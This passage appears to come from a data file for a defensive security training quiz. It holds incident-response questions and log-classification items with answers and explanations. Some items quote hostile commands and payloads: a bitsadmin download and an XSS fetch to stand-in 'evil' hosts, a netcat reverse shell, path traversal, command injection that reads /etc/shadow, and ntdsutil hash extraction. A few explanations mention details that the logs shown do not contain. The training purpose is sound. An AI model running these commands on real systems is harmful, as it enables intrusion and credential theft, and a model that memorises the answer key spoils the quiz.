        "Rename the constant variable from KEY to TEMP_ID"
      ],
      answer: "Proxy requests through an authenticated backend API",
      why: "Anything shipped inside a client binary (APK/IPA/JS) can be decompiled and extracted."
    },
    {
      prompt: "A user reports their mouse cursor moving on its own and opening banking tabs while away from their desk, though AV finds no malware. What should you check?",
      options: [
        "Legitimate RMM tools like AnyDesk or ScreenConnect",
        "Workstation display refresh rate and DPI settings",
        "External HDMI monitor cable electromagnetic shielding",
        "Wireless Bluetooth mouse battery charge percentage"
      ],
      answer: "Legitimate RMM tools like AnyDesk or ScreenConnect",
      why: "Threat actors increasingly install legitimate signed RMM software to maintain interactive GUI access without triggering AV."
    },
    {
      prompt: "An organization's password reset endpoint allows unlimited requests and returns 'Email sent' for valid accounts vs. 'User not found' for invalid ones. What flaw is this?",
      options: [
        "Account and username enumeration vulnerability",
        "Stack-based memory buffer overflow condition",
        "Multi-threaded database write race condition",
        "Cross-origin iframe UI redressing clickjacking"
      ],
      answer: "Account and username enumeration vulnerability",
      why: "Different responses allow attackers to harvest valid employee email addresses for targeted phishing."
    },
    {
      prompt: "A compromised Linux host has an active reverse shell to '203.0.113.19:9001', but the binary on disk was deleted ('(deleted)' in /proc/PID/exe). How can you recover it?",
      options: [
        "Copy the binary directly from /proc/<PID>/exe now",
        "Reboot the Linux server immediately to flush RAM",
        "Run apt update to restore deleted system files",
        "Inspect mount entries inside the /etc/fstab file"
      ],
      answer: "Copy the binary directly from /proc/<PID>/exe now",
      why: "Linux keeps the inode open in memory as long as the process runs, allowing forensic recovery via '/proc/<PID>/exe'."
    },
    {
      prompt: "Your SOC receives an alert that a user's MFA push was approved after 18 rapid consecutive denied pushes at 2:15 AM. What attack succeeded?",
      options: [
        "MFA Fatigue push bombing social engineering",
        "Carrier SIM swapping mobile number hijack",
        "Kerberos Pass-the-Ticket lateral authentication",
        "Upstream ISP BGP routing table hijacking"
      ],
      answer: "MFA Fatigue push bombing social engineering",
      why: "Flooding a user's phone with push notifications until they tap 'Approve' out of frustration or confusion is MFA fatigue."
    },
    {
      prompt: "Which mitigation directly stops MFA Fatigue / Push Bombing attacks?",
      options: [
        "Enforcing FIDO2 passkeys or number-matching MFA",
        "Shortening password rotation from 90 to 60 days",
        "Hiding the company VPN login URL from search",
        "Disabling VPN split-tunnel routing on laptops"
      ],
      answer: "Enforcing FIDO2 passkeys or number-matching MFA",
      why: "Phishing-resistant FIDO2/passkeys and number matching prevent blind one-tap push approvals."
    },
    {
      prompt: "An attacker exploits a deserialization flaw in a Java application server to achieve Remote Code Execution (RCE). What is the safest architectural fix?",
      options: [
        "Avoid untrusted deserialization and use strict JSON",
        "Compress serialized Java byte streams with GZIP",
        "Increase maximum JVM heap memory allocation size",
        "Modify the HTTP response Server banner string"
      ],
      answer: "Avoid untrusted deserialization and use strict JSON",
      why: "Native binary deserialization of untrusted inputs allows gadget-chain code execution."
    },
    {
      prompt: "During an investigation, you find an attacker modified Windows registry key 'HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run'. What is their goal?",
      options: [
        "Establishing persistence across user system logons",
        "Disabling Windows Defender Firewall packet logs",
        "Flushing the local workstation DNS resolver cache",
        "Updating the operating system regional timezone"
      ],
      answer: "Establishing persistence across user system logons",
      why: "Entries under the CurrentVersion\\Run registry key execute automatically whenever a user logs in."
    },
    {
      prompt: "A cloud security posture tool flags an RDS database snapshot shared publicly ('all' AWS accounts). What happens if an attacker copies that snapshot?",
      options: [
        "They can restore it and read the full database",
        "Nothing because snapshots exclude table row data",
        "AWS automatically blocks cross-account restores",
        "It only reveals empty database schema headers"
      ],
      answer: "They can restore it and read the full database",
      why: "A public unencrypted RDS snapshot lets anyone spin up a clone of your database in minutes."
    },
    {
      prompt: "An attacker compromises a VPN concentrator and steals active session cookies from memory, bypassing MFA. What must you do after patching the appliance?",
      options: [
        "Invalidate all sessions and rotate signing secrets",
        "Restart only the administrative web UI service",
        "Ask remote staff to clear local browser history",
        "Disable split-horizon DNS on the VPN profile"
      ],
      answer: "Invalidate all sessions and rotate signing secrets",
      why: "Stolen session tokens remain valid until server-side session state and signing keys are rotated."
    },
    {
      prompt: "You notice a spike in HTTP 429 responses on your search API, followed by HTTP 200 responses from rotating residential proxy IPs scraping your catalog. What defense helps?",
      options: [
        "Bot management, behavioral limits, and API auth",
        "Disabling TLS 1.3 cipher suites on load balancers",
        "Turning off Web Application Firewall access logs",
        "Increasing backend database connection timeouts"
      ],
      answer: "Bot management, behavioral limits, and API auth",
      why: "IP-only rate limits fail against distributed residential proxies; token/behavioral controls are needed."
    },
    {
      prompt: "A Windows workstation's hosts file ('C:\\Windows\\System32\\drivers\\etc\\hosts') was modified to point 'microsoftonline.com' to '198.51.100.210'. What is the effect?",
      options: [
        "Local DNS hijacking to a credential harvester",
        "Faster Office 365 single sign-on authentication",
        "Automatic blocking of malicious phishing domains",
        "Enabling split-tunnel VPN routing for cloud apps"
      ],
      answer: "Local DNS hijacking to a credential harvester",
      why: "The local hosts file overrides DNS resolution, silently sending users to a credential harvester."
    },
    {
      prompt: "A security analyst finds 'vssadmin.exe', 'wbadmin.exe', and 'bcdedit.exe' executed in rapid succession on a file server. What does 'bcdedit /set {default} recoveryenabled no' do?",
      options: [
        "Disables Windows startup repair to block recovery",
        "Accelerates cold boot times on NVMe SSD drives",
        "Creates a clean backup of the Master Boot Record",
        "Enables hardware-assisted Hyper-V virtualization"
      ],
      answer: "Disables Windows startup repair to block recovery",
      why: "Ransomware disables Windows Recovery Environment (WinRE) so administrators cannot easily boot into repair tools."
    },
    {
      prompt: "An attacker exploits a GraphQL API by sending deeply nested circular queries ('user { friends { friends { friends ... } } }') that crash CPU. What attack is this?",
      options: [
        "Application-layer DoS via GraphQL query depth",
        "Classic UNION-based SQL Injection data dump",
        "Local subnet ARP cache poisoning interception",
        "Reflected Cross-Site Scripting cookie theft"
      ],
      answer: "Application-layer DoS via GraphQL query depth",
      why: "Unbounded nested GraphQL queries cause exponential backend database lookups and CPU exhaustion."
    },
    {
      prompt: "After a phishing incident, you need to purge the malicious email from all 1,200 employee mailboxes immediately. Which capability performs this?",
      options: [
        "Email Content Search and Purge remediation playbook",
        "Flushing local DNS caches via Windows Group Policy",
        "Rebooting the internal DHCP IP address server",
        "Blocking outbound TCP port 443 at the perimeter"
      ],
      answer: "Email Content Search and Purge remediation playbook",
      why: "Clawing back delivered phishing messages across all mailboxes prevents additional users from clicking."
    },
    {
      prompt: "A developer accidentally commits an SSH private key ('id_rsa') to a private repository that 40 contractors have read access to. What is the proper remediation?",
      options: [
        "Generate a new SSH keypair and revoke the old key",
        "Delete the file in a new commit and keep old key",
        "Ask the 40 contractors not to inspect Git history",
        "Rename the private key file from id_rsa to notes"
      ],
      answer: "Generate a new SSH keypair and revoke the old key",
      why: "Once a private key is exposed in Git history, it must be treated as compromised and rotated everywhere."
    },
    {
      prompt: "IDS alerts show outbound ICMP Echo Request packets from an internal host containing 1,400-byte payloads of encrypted data instead of standard ping padding. What is this?",
      options: [
        "Covert ICMP tunneling for data exfiltration",
        "Standard network path MTU discovery probing",
        "Windows Update peer-to-peer delivery packets",
        "Local VLAN ARP broadcast storm congestion"
      ],
      answer: "Covert ICMP tunneling for data exfiltration",
      why: "Encoding data inside ICMP ping payloads bypasses firewalls that allow outbound pings."
    },
    {
      prompt: "An attacker gains access to a Kubernetes cluster and reads Secrets across namespaces using a compromised service account token. How should Kubernetes Secrets be hardened?",
      options: [
        "Enforce strict RBAC, KMS encryption, and vaults",
        "Store credentials in plaintext inside ConfigMaps",
        "Grant cluster-admin to default service accounts",
        "Disable TLS encryption on the kube-apiserver"
      ],
      answer: "Enforce strict RBAC, KMS encryption, and vaults",
      why: "Kubernetes Secrets are only base64-encoded by default and must be protected with RBAC and KMS encryption."
    },
    {
      prompt: "A user calls the helpdesk claiming to be a VP traveling abroad who lost their phone and needs MFA reset immediately to join a board call. What should the helpdesk do?",
      options: [
        "Enforce strict out-of-band identity verification",
        "Reset MFA immediately so the VP joins on time",
        "Disable MFA permanently on the executive account",
        "Email a temporary password to a personal Gmail"
      ],
      answer: "Enforce strict out-of-band identity verification",
      why: "Helpdesk social engineering is a primary initial-access method used by modern ransomware affiliates."
    },
    {
      prompt: "Web server logs show thousands of requests to '/wp-login.php' and '/xmlrpc.php' from a botnet on a static marketing site built with plain HTML/CSS. What is the risk level?",
      options: [
        "Low-risk automated scanning noise on static HTML",
        "Critical active SQL database breach in progress",
        "Active ransomware encrypting static HTML pages",
        "Domain controller Kerberoasting ticket theft"
      ],
      answer: "Low-risk automated scanning noise on static HTML",
      why: "Automated bots constantly spray WordPress paths across the entire IPv4 space regardless of tech stack."
    },
    {
      prompt: "An attacker exploits a race condition (TOCTOU) in a gift-card redemption API by sending 20 simultaneous requests to redeem a $50 balance 20 times. What control fixes this?",
      options: [
        "Atomic database row locking and idempotency keys",
        "Hiding the redeem button via CSS after one click",
        "Switching API payloads from JSON to XML format",
        "Enabling wildcard CORS headers on the endpoint"
      ],
      answer: "Atomic database row locking and idempotency keys",
      why: "Atomic database locking ensures concurrent threads cannot read the same balance before it is decremented."
    },
    {
      prompt: "You discover an unauthorized browser extension installed across 30 corporate Chrome browsers reading DOM contents on login pages. How can IT prevent malicious extensions?",
      options: [
        "Enforce a browser extension allowlist via MDM/GPO",
        "Ask employees to install only 5-star extensions",
        "Disable JavaScript execution across all websites",
        "Flush workstation DNS caches every Friday night"
      ],
      answer: "Enforce a browser extension allowlist via MDM/GPO",
      why: "Enterprise browser policies let administrators block all extensions except explicitly approved business tools."
    },
    {
      prompt: "During containment of an Active Directory breach, you reset the KRBTGT password once. Why do incident responders reset KRBTGT TWICE (at least 10 hours apart)?",
      options: [
        "AD keeps two KRBTGT hashes so two resets purge both",
        "Active Directory ignores the first reset command",
        "It synchronizes NTP clocks across domain servers",
        "It automatically uninstalls rogue EDR sensors"
      ],
      answer: "AD keeps two KRBTGT hashes so two resets purge both",
      why: "Because AD keeps two password histories for KRBTGT to avoid replication glitches, two resets are required to purge stolen hashes."
    },
    {
      prompt: "A SaaS vendor notifies you that their support portal was breached and API tokens for customer integrations may have been exposed. What is your FIRST action?",
      options: [
        "Rotate vendor API tokens and audit usage logs",
        "Delete your company's entire production database",
        "Ignore the notice since vendor breaches are isolated",
        "Post your API keys publicly to test validity"
      ],
      answer: "Rotate vendor API tokens and audit usage logs",
      why: "Third-party vendor breaches require immediate credential rotation and log review for downstream impact."
    },
    {
      prompt: "EDR detects 'bitsadmin.exe /transfer myjob /download /priority high http://evil.net C:\\Temp\\a.exe'. What Windows feature is being abused?",
      options: [
        "BITS service abused for stealthy payload download",
        "BitLocker full-disk volume encryption management",
        "Windows Subsystem for Linux kernel integration",
        "Remote Desktop Gateway HTTPS tunnel encapsulation"
      ],
      answer: "BITS service abused for stealthy payload download",
      why: "Attackers abuse BITS jobs to download payloads asynchronously and survive reboots."
    },
    {
      prompt: "An attacker compromises an unpatched Confluence server and installs a crypto-miner consuming 99% CPU. Why must you treat this as a full breach rather than just killing the miner?",
      options: [
        "The initial RCE remains open with likely backdoors",
        "Crypto-miners permanently melt CPU silicon fast",
        "Killing the miner process deletes the Linux kernel",
        "Miners automatically wipe S3 buckets upon exit"
      ],
      answer: "The initial RCE remains open with likely backdoors",
      why: "A crypto-miner proves an attacker achieved remote code execution and could have pivoted deeper."
    },
    {
      prompt: "You find an attacker used 'ntdsutil.exe \"ac i ntds\" \"ifm\" \"create full C:\\Temp\"' on a domain controller. What did they just extract?",
      options: [
        "Active Directory ntds.dit database password hashes",
        "Guest wireless network DHCP lease allocations",
        "Microsoft IIS web server HTTP access log files",
        "Local Windows Update offline installer packages"
      ],
      answer: "Active Directory ntds.dit database password hashes",
      why: "Abusing ntdsutil's Install From Media (IFM) feature creates a clean copy of ntds.dit for offline hash dumping."
    },
    {
      prompt: "A web developer enables 'Access-Control-Allow-Origin: *' along with 'Access-Control-Allow-Credentials: true' on an authenticated API. What risk does this create?",
      options: [
        "Malicious sites can read authenticated API data",
        "It blocks legitimate mobile app users from login",
        "It disables TLS certificate validation globally",
        "It exposes local server SSH private key files"
      ],
      answer: "Malicious sites can read authenticated API data",
      why: "Overly permissive CORS policies allow hostile origins to read authenticated API responses."
    },
    {
      prompt: "Security alerts show a spike in DNS NXDOMAIN responses from a single workstation querying random 18-character '.xyz' domains. What is likely running on that host?",
      options: [
        "Malware using a Domain Generation Algorithm (DGA)",
        "A user mistyping web URLs 500 times per minute",
        "Routine Windows Time clock synchronization jobs",
        "Automated TLS wildcard certificate renewals"
      ],
      answer: "Malware using a Domain Generation Algorithm (DGA)",
      why: "DGA malware generates hundreds of pseudo-random domains daily, causing high NXDOMAIN spikes until it hits the active C2 domain."
    },
    {
      prompt: "An attacker gains access to a CI/CD pipeline and injects a step that prints masked GitHub Actions secrets to base64 in the public build log. What must happen immediately?",
      options: [
        "Revoke and rotate every exposed workflow secret",
        "Delete the build log so encoded secrets stay safe",
        "Rename the affected GitHub repository branch",
        "Convert the workflow file from YAML into JSON"
      ],
      answer: "Revoke and rotate every exposed workflow secret",
      why: "Any secret printed (even encoded) in a CI log must be rotated immediately."
    },
    {
      prompt: "During an incident, your primary Windows domain controllers are encrypted, and you need to restore AD from backup. What critical step prevents re-introducing backdoors?",
      options: [
        "Restore pre-compromise backup and reset KRBTGT twice",
        "Restore yesterday's backup taken during encryption",
        "Keep all existing Domain Admin passwords unchanged",
        "Disable Windows Firewall on the restored servers"
      ],
      answer: "Restore pre-compromise backup and reset KRBTGT twice",
      why: "Restoring a pre-compromise clean backup and resetting KRBTGT prevents lingering persistence."
    },
    {
      prompt: "A user reports receiving a password reset SMS code they didn't request, followed by their phone suddenly losing cellular signal ('SOS Only'). What attack is happening?",
      options: [
        "Carrier SIM swapping mobile number hijack",
        "Proximity Bluetooth BlueBorne kernel exploit",
        "Local coffee shop Wi-Fi Evil Twin rogue AP",
        "Satellite GPS location spoofing interference"
      ],
      answer: "Carrier SIM swapping mobile number hijack",
      why: "Sudden loss of cellular service paired with MFA reset alerts signals an attacker ported the victim's phone number to a new SIM."
    },
    {
      prompt: "You discover an internal Git server is exposed to the internet without authentication, and threat intel shows it was indexed by Shodan 3 days ago. What do you assume?",
      options: [
        "All exposed code and secrets have been compromised",
        "Nobody found it without a Google search link",
        "Only the single most recent commit was visible",
        "Shodan automatically restricts exposed servers"
      ],
      answer: "All exposed code and secrets have been compromised",
      why: "Internet-wide scanners and automated bots index and clone exposed services within hours."
    },
    {
      prompt: "A server is compromised via Server-Side Template Injection (SSTI) when user input '{{7*7}}' renders as '49' in a web page. Why is SSTI critical?",
      options: [
        "Attackers can escape sandboxes for full RCE",
        "It only alters frontend CSS font sizes briefly",
        "It clears session cookies for that single tab",
        "It triggers a harmless HTTP 404 page error"
      ],
      answer: "Attackers can escape sandboxes for full RCE",
      why: "Template engines (Jinja2, Twig, Freemarker) can invoke underlying OS classes if user input is concatenated directly into templates."
    },
    {
      prompt: "Your team finishes a major incident response and realizes firewall log retention was only 48 hours, hiding the attacker's initial entry 10 days earlier. Where is this addressed?",
      options: [
        "Lessons Learned updating log retention policies",
        "Initial Containment phase of the current ticket",
        "Purging the remaining 48 hours of firewall logs",
        "Disabling firewall alerts to conserve storage"
      ],
      answer: "Lessons Learned updating log retention policies",
      why: "Identifying visibility gaps and upgrading telemetry retention is a core output of Lessons Learned."
    },
    {
      prompt: "An attacker uses 'schtasks /create /tn \"WindowsUpdateCheck\" /tr \"C:\\ProgramData\\svchost.exe\" /sc onstart /ru SYSTEM' on a compromised host. What tactics are combined here?",
      options: [
        "Persistence, Privilege Escalation, and Masquerading",
        "Active Reconnaissance and Resource Development",
        "Data Exfiltration and Public Website Defacement",
        "Credential Dumping and Network Packet Sniffing"
      ],
      answer: "Persistence, Privilege Escalation, and Masquerading",
      why: "Naming a binary 'svchost.exe' in ProgramData and scheduling it to run at boot as SYSTEM blends masquerading, persistence, and SYSTEM execution."
    }
  ],
  log: [
    {
      source: "Apache Access Log",
      log: `185.220.101.4 - - [20/Dec/2026:14:12:09 +0000] "GET /products.php?id=1%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1" 200 4812`,
      options: [
        "SQL Injection UNION SELECT database query attempt",
        "Directory traversal reading local system files",
        "Routine storefront product catalog search query",
        "Reflected Cross-Site Scripting session cookie theft"
      ],
      answer: "SQL Injection UNION SELECT database query attempt",
      why: "The URL parameter injects 'UNION SELECT username,password FROM users--' to extract database credentials."
    },
    {
      source: "Linux /var/log/auth.log",
      log: `Dec 20 09:00:01 web01 CRON[14210]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)`,
      options: [
        "Routine scheduled root cron job session execution",
        "External SSH password brute-force login attempt",
        "Linux kernel panic memory allocation crash dump",
        "Outbound interactive netcat reverse shell tunnel"
      ],
      answer: "Routine scheduled root cron job session execution",
      why: "Standard Linux cron daemon opening a routine scheduled session as root."
    },
    {
      source: "Nginx Access Log",
      log: `91.132.44.19 - - [20/Dec/2026:16:04:51 +0000] "GET /download?file=../../../../../../etc/passwd HTTP/1.1" 200 2190`,
      options: [
        "Directory path traversal reading /etc/passwd",
        "Local subnet ARP cache poisoning interception",
        "Volumetric DNS amplification reflection attack",
        "Routine static frontend image asset download"
      ],
      answer: "Directory path traversal reading /etc/passwd",
      why: "Repeated '../' sequences escape the web root to read '/etc/passwd' (and returned HTTP 200!)."
    },
    {
      source: "Windows Security Event Log (ID 4625)",
      log: `EventID=4625 | AccountName=Administrator | SourceIP=10.10.4.88 | LogonType=3 | FailureReason=Unknown user name or bad password (x340 in 60s)`,
      options: [
        "Automated SMB network password brute-force burst",
        "Successful interactive workstation console logon",
        "Scheduled Active Directory Group Policy refresh",
        "Routine Windows Defender signature definition sync"
      ],
      answer: "Automated SMB network password brute-force burst",
      why: "Event ID 4625 is a failed logon; 340 LogonType 3 (network) failures in 60 seconds indicates automated password guessing."
    },
    {
      source: "Firewall Traffic Log",
      log: `SRC=10.20.5.14 DST=8.8.8.8 PROTO=UDP SPT=54122 DPT=53 ACTION=ALLOW BYTES=74`,
      options: [
        "Routine outbound UDP DNS name resolution lookup",
        "Unauthorized outbound RDP desktop exfiltration",
        "External perimeter horizontal TCP port scan sweep",
        "Volumetric ICMP echo ping flood denial of service"
      ],
      answer: "Routine outbound UDP DNS name resolution lookup",
      why: "A tiny 74-byte UDP packet to 8.8.8.8 on port 53 is a routine DNS resolution request."
    },
    {
      source: "Web Application Firewall (WAF)",
      log: `client_ip=45.33.12.90 method=POST uri=/comment body="user=<script>fetch('http://evil.co)<\/script>"`,
      options: [
        "Stored Cross-Site Scripting cookie theft payload",
        "Active Directory LDAP filter injection exploit",
        "Volumetric TCP SYN flood connection exhaustion",
        "Valid user comment HTML rich-text formatting"
      ],
      answer: "Stored Cross-Site Scripting cookie theft payload",
      why: "Injecting a <script> tag that exfiltrates 'document.cookie' via POST is an XSS payload."
    },
    {
      source: "Windows Security Event Log (ID 1102)",
      log: `EventID=1102 | SubjectUserName=svc_backup | Message="The audit log was cleared."`,
      options: [
        "Defense evasion wiping Windows Security audit logs",
        "Routine automated SIEM log archive rotation job",
        "Standard helpdesk user password reset confirmation",
        "Scheduled Windows Print Spooler service restart"
      ],
      answer: "Defense evasion wiping Windows Security audit logs",
      why: "Event ID 1102 indicates someone manually wiped the Windows Security audit log to cover tracks."
    },
    {
      source: "Sysmon Process Creation (Event ID 1)",
      log: `ParentImage=C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE | Image=C:\\Windows\\System32\\cmd.exe | CommandLine=cmd.exe /c powershell -nop -w hidden -enc JABj...`,
      options: [
        "Malicious Office macro launching encoded PowerShell",
        "Routine Microsoft Word background spellcheck task",
        "Automated Windows Update cumulative patch installer",
        "Standard Office document PDF export background job"
      ],
      answer: "Malicious Office macro launching encoded PowerShell",
      why: "Microsoft Word spawning cmd.exe and a hidden, base64-encoded PowerShell window is classic macro malware."
    },
    {
      source: "Linux /var/log/auth.log",
      log: `Dec 20 11:30:14 app02 sshd[9912]: Accepted publickey for ubuntu from 10.0.1.5 port 51922 ssh2: RSA SHA256:k8LmN...`,
      options: [
        "Authorized SSH public-key logon from jump host",
        "Failed external root password brute-force attack",
        "Linux SSH daemon memory buffer overflow crash",
        "Unauthorized cleartext Telnet remote shell login"
      ],
      answer: "Authorized SSH public-key logon from jump host",
      why: "Standard public-key SSH authentication from an internal jump-host IP (10.0.1.5)."
    },
    {
      source: "Firewall Egress Log",
      log: `SRC=10.20.8.105 DST=198.51.100.77 PROTO=TCP SPT=49811 DPT=4444 ACTION=ALLOW BYTES=184920`,
      options: [
        "Outbound C2 reverse shell connection on port 4444",
        "Routine encrypted HTTPS web browser page load",
        "Internal network laser printer spooler submission",
        "Automated NTP network clock synchronization sync"
      ],
      answer: "Outbound C2 reverse shell connection on port 4444",
      why: "Outbound traffic to an external IP on TCP 4444 (default Metasploit handler port) strongly indicates a reverse shell."
    },
    {
      source: "Apache Access Log",
      log: `10.1.2.40 - - [20/Dec/2026:12:00:05 +0000] "GET /healthz HTTP/1.1" 200 15 "-" "kube-probe/1.29"`,
      options: [
        "Routine Kubernetes cluster liveness health probe",
        "Automated Nikto web server vulnerability scanner",
        "OS command injection shell execution attempt",
        "Distributed botnet credential stuffing login wave"
      ],
      answer: "Routine Kubernetes cluster liveness health probe",
      why: "Internal cluster IP querying '/healthz' with the 'kube-probe' user-agent is standard container orchestration health monitoring."
    },
    {
      source: "Web Access Log",
      log: `203.0.113.55 - - [20/Dec/2026:18:22:10 +0000] "GET /ping.php?host=127.0.0.1;cat%20/etc/shadow HTTP/1.1" 500 312`,
      options: [
        "OS command injection chaining cat /etc/shadow",
        "Cross-Site Request Forgery state-changing request",
        "Routine network administrator ICMP latency check",
        "Transient TLS handshake certificate timeout error"
      ],
      answer: "OS command injection chaining cat /etc/shadow",
      why: "Using a semicolon ';' to chain 'cat /etc/shadow' onto a host parameter is OS command injection."
    },
    {
      source: "AWS CloudTrail",
      log: `eventName=StopLogging | userIdentity.arn=arn:aws:iam::123456789012:user/temp-contractor | sourceIPAddress=185.100.87.202`,
      options: [
        "Attacker disabling CloudTrail audit trail logging",
        "Routine S3 storage bucket lifecycle cleanup task",
        "Automated EC2 Auto Scaling group scale-in event",
        "Standard IAM console user password rotation job"
      ],
      answer: "Attacker disabling CloudTrail audit trail logging",
      why: "Calling CloudTrail 'StopLogging' blinds defenders to subsequent cloud actions—a critical severity event."
    },
    {
      source: "DNS Query Log",
      log: `client=10.15.2.9 query=github.com type=A response=140.82.112.6`,
      options: [
        "Routine developer API DNS A-record name lookup",
        "Malware Domain Generation Algorithm C2 beacon",
        "Unauthorized authoritative DNS zone transfer",
        "Local VLAN ARP spoofing gateway redirection"
      ],
      answer: "Routine developer API DNS A-record name lookup",
      why: "Standard A-record lookup for github.com resolving to GitHub's official IP space."
    },
    {
      source: "Web Access Log",
      log: `77.88.5.12 - - [20/Dec/2026:03:14:02 +0000] "GET /.env HTTP/1.1" 404 162 "-" "python-requests/2.31.0"`,
      options: [
        "Automated recon bot scanning for exposed .env keys",
        "Routine web browser website favicon icon fetch",
        "Internal disaster recovery database backup script",
        "Valid third-party OAuth callback token redirect"
      ],
      answer: "Automated recon bot scanning for exposed .env keys",
      why: "Automated Python bots scan web servers for '/.env' files hoping to steal database and API keys."
    },
    {
      source: "Windows Security Event Log (ID 4720)",
      log: `EventID=4720 | SubjectUserName=IIS_APPPOOL\\DefaultAppPool | TargetUserName=sysadmin_backup | Message="A user account was created."`,
      options: [
        "Web shell creating rogue local administrator user",
        "Automated HR new-hire account provisioning sync",
        "Scheduled Windows cumulative feature update task",
        "Standard employee self-service password reset"
      ],
      answer: "Web shell creating rogue local administrator user",
      why: "An IIS web application pool account should never create new Windows user accounts; this indicates web server compromise."
    },
    {
      source: "Linux /var/log/syslog",
      log: `Dec 20 04:00:02 db01 systemd[1]: Starting Daily apt download activities...`,
      options: [
        "Routine scheduled Ubuntu apt package cache check",
        "Malicious kernel rootkit module load persistence",
        "Unauthorized bulk database exfiltration over FTP",
        "Local process fork-bomb denial of service crash"
      ],
      answer: "Routine scheduled Ubuntu apt package cache check",
      why: "Routine Ubuntu/Debian systemd timer checking for package updates."
    },
    {
      source: "Proxy Outbound Log",
      log: `user=jdoe url=https://transfer.sh method=PUT bytes_out=492810240`,
      options: [
        "Large 492 MB unauthorized database exfiltration",
        "Routine Windows OS diagnostic telemetry upload",
        "Standard inbound email attachment download scan",
        "Encrypted corporate Zoom video conference stream"
      ],
      answer: "Large 492 MB unauthorized database exfiltration",
      why: "Uploading a ~492 MB compressed archive ('finance_db_dump.7z') via HTTP PUT to a public file-sharing site indicates exfiltration."
    },
    {
      source: "SSH Auth Log",
      log: `Dec 20 19:45:11 bast01 sshd[3104]: Failed password for invalid user admin from 45.155.205.9 port 44192 ssh2`,
      options: [
        "External SSH scanner probing invalid admin user",
        "Authorized SFTP nightly financial file transfer",
        "Local data center console reboot maintenance",
        "Internal subnet DHCP IP lease expiration notice"
      ],
      answer: "External SSH scanner probing invalid admin user",
      why: "External IP attempting to log in as non-existent user 'admin' over SSH."
    },
    {
      source: "Windows Security Event Log (ID 4624)",
      log: `EventID=4624 | AccountName=cameryn | LogonType=2 | WorkstationName=CORP-LT-09 | Time=08:58:12`,
      options: [
        "Routine interactive local workstation logon",
        "Lateral Pass-the-Hash remote NTLM network logon",
        "Active Directory Kerberoasting TGS ticket dump",
        "Defense evasion tampering with audit policies"
      ],
      answer: "Routine interactive local workstation logon",
      why: "Event ID 4624 with LogonType 2 at 8:58 AM is a standard local keyboard/screen sign-in."
    },
    {
      source: "Kubernetes Audit Log",
      log: `{"verb":"create","objectRef":{"resource":"pods","namespace":"kube-system","name":"debug-priv"},"user":{"username":"system:serviceaccount:default:web-sa"},"requestObject":{"spec":{"hostPID":true,"containers":[{"securityContext":{"privileged":true}}]}}}`,
      options: [
        "Privileged pod creation container escape attempt",
        "Routine Horizontal Pod Autoscaler replica scale",
        "Scheduled CoreDNS ConfigMap cluster reload",
        "Automated etcd database snapshot backup job"
      ],
      answer: "Privileged pod creation container escape attempt",
      why: "A default namespace service account creating a privileged pod with 'hostPID: true' inside 'kube-system' is a classic cluster takeover vector."
    },
    {
      source: "Zeek DNS Log",
      log: `ts=1734730112.44 id.orig_h=10.12.4.19 id.resp_h=10.12.0.2 proto=udp query=wpad.corp.local qtype_name=A rcode_name=NXDOMAIN`,
      options: [
        "Routine Windows Proxy Auto-Discovery DNS query",
        "Active upstream ISP BGP routing table hijack",
        "Blind SQL Injection tunneled over DNS queries",
        "Outbound ransomware encryption key exchange"
      ],
      answer: "Routine Windows Proxy Auto-Discovery DNS query",
      why: "Windows clients routinely query 'wpad.corp.local' on startup to check for proxy settings, often receiving NXDOMAIN if WPAD isn't deployed."
    },
    {
      source: "AWS GuardDuty Finding",
      log: `Type: Stealth:IAMUser/CloudTrailLoggingDisabled | Principal: arn:aws:iam::991028374650:user/dev-intern | RemoteIP: 185.220.102.8 (Tor Exit Node)`,
      options: [
        "Defense evasion disabling logs from Tor exit IP",
        "Routine AWS Organizations monthly billing sync",
        "Scheduled CloudFormation template drift check",
        "Automated S3 Glacier cold archive transition"
      ],
      answer: "Defense evasion disabling logs from Tor exit IP",
      why: "Disabling CloudTrail logging from a Tor exit node IP is high-confidence malicious defense evasion."
    },
    {
      source: "Linux auditd Log",
      log: `type=SYSCALL msg=audit(1734731002.11:884): arch=c000003e syscall=59 success=yes exit=0 comm="nc" exe="/usr/bin/nc.openbsd" a0="198.51.100.14" a1="443" a2="-e" a3="/bin/bash"`,
      options: [
        "Netcat reverse shell spawning interactive bash",
        "Routine encrypted HTTPS curl API health check",
        "Scheduled system logrotate archive compression",
        "Local systemd journal memory buffer flush job"
      ],
      answer: "Netcat reverse shell spawning interactive bash",
      why: "'syscall=59' (execve) executing 'nc -e /bin/bash' to an external IP is an interactive reverse shell."
    },
    {
      source: "Windows Security Event Log (ID 4769)",
      log: `EventID=4769 | ServiceName=MSSQLSvc/db-prod01.corp.local:1433 | TicketEncryptionType=0x17 (RC4-HMAC) | ClientAddress=10.20.9.44 (x38 in 2s)`,
      options: [
        "Kerberoasting requesting RC4-encrypted tickets",
        "Routine workstation Group Policy refresh sync",
        "Automated BitLocker recovery key AD backup",
        "Scheduled Windows Defender quick malware scan"
      ],
      answer: "Kerberoasting requesting RC4-encrypted tickets",
      why: "Requesting dozens of service tickets forcing weak RC4 encryption (0x17) in 2 seconds is a textbook Kerberoasting signature."
    },
    {
      source: "PostgreSQL Audit Log",
      log: `2026-12-20 15:11:04 UTC [4412]: user=app_readonly,db=orders LOG: statement: SELECT id, status, total FROM orders WHERE customer_id = $1;`,
      options: [
        "Routine parameterized application SQL query",
        "Malicious UNION-based SQL Injection table dump",
        "Stacked SQL query attempting to drop tables",
        "Unauthorized database superuser escalation"
      ],
      answer: "Routine parameterized application SQL query",
      why: "Standard read-only parameterized SQL query ('$1') fetching a single customer's orders."
    },
    {
      source: "Suricata IDS Alert",
      log: `[**] [1:2024897:4] ET EXPLOIT EternalBlue SMB Remote Code Execution Attempt [**] [Classification: Attempted Administrator Privilege Gain] [Priority: 1] {TCP} 10.40.2.15:49210 -> 10.40.2.88:445`,
      options: [
        "Internal lateral movement via MS17-010 exploit",
        "Routine local network laser printer discovery",
        "Standard NTP network clock synchronization",
        "Authorized internal HTTPS API webhook event"
      ],
      answer: "Internal lateral movement via MS17-010 exploit",
      why: "One internal host firing MS17-010 (EternalBlue) SMB exploit packets at another internal IP indicates active lateral movement."
    },
    {
      source: "Nginx Access Log",
